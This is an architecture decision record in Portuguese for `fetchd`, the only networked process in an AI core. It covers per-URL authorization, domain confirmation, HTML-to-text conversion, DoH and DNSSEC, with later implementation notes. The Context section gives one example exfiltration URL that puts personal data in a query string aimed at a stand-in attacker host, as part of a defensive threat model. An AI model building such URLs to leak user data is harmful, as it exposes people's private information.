# ADR 0090: `fetchd`: a rede da IA, DoH e DNSSEC

- Status: aceita (aprovada pelo Eduardo em 2026-12-24)
- Data: 2026-12-24
- Origem: backlog do M8, T-810 (SDD v1.0, seções 10.1, 10.2 e 12); T-659 e T-735, adiadas para o M8
- Relaciona-se com: ADR 0068 (`NetAccess`, item 7), 0069 (item 2), 0070 (`tlsd`), 0071 (certificados), 0073 e 0076 (DNS seguro), 0083, 0085, 0086

## Contexto

A IA não tem rede direta (SDD 10.2): ela pede ao `ai-exec`, que usa ferramentas de rede com política e auditoria. Falta a ferramenta. Ela lê HTTP e HTML de servidores quaisquer, a entrada mais hostil do sistema, e não deve morar no `ai-exec`, que decide o que executar.

A saída também é um risco: buscar `https://atacante.example/?q=<dado pessoal>` vaza sem precisar de `POST`.

O DoH e o DNSSEC foram adiados do M6 e do M7. O DNS seguro por DoT já é o padrão do `netd` (ADR 0076).

## Decisão

1. **Processo `fetchd`**, o único do AI Core com `NetAccess`. Serve a ferramenta `web.fetch(url)` (R2) e nada mais. Cada busca exige autorização do `policyd` para aquela URL exata (ADR 0086).
2. **O que ele faz:** só `GET`, só HTTPS pelo `tlsd`, HTTP/1.1 com cliente próprio (`lib/ohttp`). Sem cookies, sem autenticação, sem `Referer`, com um `User-Agent` fixo e genérico, igual em todas as máquinas. Resposta de até 2 MiB e 30 s.
3. **Redirecionamento** para outro domínio não é seguido: volta ao `ai-exec` como resultado, e a URL nova precisa de autorização própria. No mesmo domínio, até 3.
4. **Destino.** Endereço interno continua barrado pelo `netd` (*DNS rebinding*, ADR 0068), e URL com endereço IP é recusada.
5. **Regras de fábrica para a saída**, em OPL:
   - primeira visita a um domínio pede confirmação, com o domínio à vista; ele entra na lista do usuário;
   - URL que contém dado `LOCAL`, da memória ou de arquivo pede confirmação sempre, com o texto que sairia;
   - URL que veio de conteúdo `EXTERNAL` já pede confirmação pela classe R2.
6. **Conteúdo.** O `fetchd` converte HTML em texto simples (sem executar nada, sem baixar imagem ou estilo) e o grava num arquivo temporário com origem `EXTERNAL` (ADR 0083, item 4). Só o `ai-reader` o interpreta. Tipos aceitos: HTML, texto e JSON.
7. **DoH** (RFC 8484), como opção do enlace DoT: o `netd` monta as mesmas consultas dentro de pedidos HTTP/1.1 do `lib/ohttp`, sobre o cano do `tlsd` da ADR 0076, sem chamada nova entre os dois. Serve às redes que bloqueiam a porta 853. O padrão continua DoT.
8. **DNSSEC** (RFC 4033 a 4035): o resolvedor valida a cadeia da raiz até a resposta, com a âncora da raiz na imagem e as verificações RSA/SHA-256 e ECDSA P-256 que a `optcrypt` já tem. Resposta com assinatura inválida é recusada; zona sem assinatura é aceita e marcada. Algoritmo desconhecido conta como zona sem assinatura, como manda a RFC.
9. **DoH e DNSSEC não bloqueiam o fechamento do M8.** São as últimas tarefas do bloco de rede.
10. **Servidor de DNS na imagem de uso real.** Continua em `netd.dns`, editado na imagem. Escolher no primeiro boot, que a ADR 0076 deixou "para o M8 em diante", vai para o M10, junto do login e da configuração inicial. Nenhum servidor é escolhido em silêncio.

## Alternativas consideradas

- **HTTP dentro do `ai-exec`:** menos um processo, mas o parser de entrada hostil ficaria junto de quem tem as ferramentas. Rejeitada.
- **Busca na web por um buscador:** útil, mas exige escolher um serviço externo e mandar a ele cada pergunta. Fica fora; o usuário pode pedir a página pelo endereço.
- **Lista fixa de domínios no manifesto:** segura, mas a ferramenta não serviria para nada fora da lista. A confirmação por domínio cumpre o papel.
- **HTTP/2 já:** a RFC 8484 o recomenda para DoH, mas é bem mais código, com histórico de falhas de negação de serviço. Adiada; um servidor que só fala HTTP/2 não funciona com DoH na v1.
- **Deixar DoH e DNSSEC para depois do M8 de novo:** possível, já que o DoT protege o caminho até o resolvedor. Ficam como não bloqueantes.

## Consequências

- O `NetAccess` do `fetchd` é o mais aberto do sistema (`tcp`, porta 443, qualquer nome público). O que o segura é a autorização por URL, que ele próprio confere: um `fetchd` tomado pode falar com qualquer servidor, mas não tem arquivos nem memória para mandar, só as URLs que recebe.
- Páginas que dependem de JavaScript voltam vazias ou pobres. O leitor diz que não achou conteúdo.
- `lib/ohttp` e o conversor de HTML são alvos de fuzz.
- Qualquer mudança no que está acima exige ADR nova.

## Decisões aprovadas

1. `fetchd` como único processo do AI Core com rede, só `GET` por HTTPS.
2. Confirmação na primeira visita a cada domínio e sempre que a URL levar dado pessoal.
3. DoH e DNSSEC no M8, sem bloquear o fechamento.
4. Escolha do servidor de DNS no primeiro boot fica para o M10.

## Notas de implementação (T-852, 2026-12-26)

- **Onde está.** `ai/fetchd`; o cliente de teste é o `ai/fetch-teste` e o cenário, `cargo xtask test web`.
- **Na imagem de sempre** desde a T-888, com 6 MiB de cota.
- **Sem hora sincronizada não há página real.** O `tlsd` só confere cadeia com o relógio sincronizado, e nada o sincroniza hoje: fora do teste, toda busca devolve `Tls`. Falta uma fonte de hora (decisão em aberto, precisa de ADR).
- **Nome, não IP.** O `Tls.open` com `ip` zero conecta por nome (`connect_name`), e o `netd` resolve pelo DNS seguro e barra o endereço interno. Logo depois do boot o enlace ainda está subindo: o `fetchd` espera por ele dentro dos 30 s.
- **Arquivos.** `/data/casa/web/pagina-*.txt`, texto de até 128 KiB, os 16 mais novos. A resposta traz o caminho relativo a `/data/casa`. O erro `Storage` diz que a página chegou e não foi gravada.
- **Registro.** O `fetchd` não grava a URL no log. A gravação das ações no `auditd` é a T-885.

## Notas de implementação (T-861, pasta da página, 2026-12-27)

- O item **Arquivos** dizia `/data/casa/web`, e as ferramentas de arquivos (ADR 0083) só enxergam a pasta do usuário, `/data/user`: o plano recebia o caminho e `files.read` não achava a página. O `fetchd` passa a gravar em `/data/user/web`, e o caminho da resposta é relativo a `/data/user`. Vale isto no lugar do texto do item.
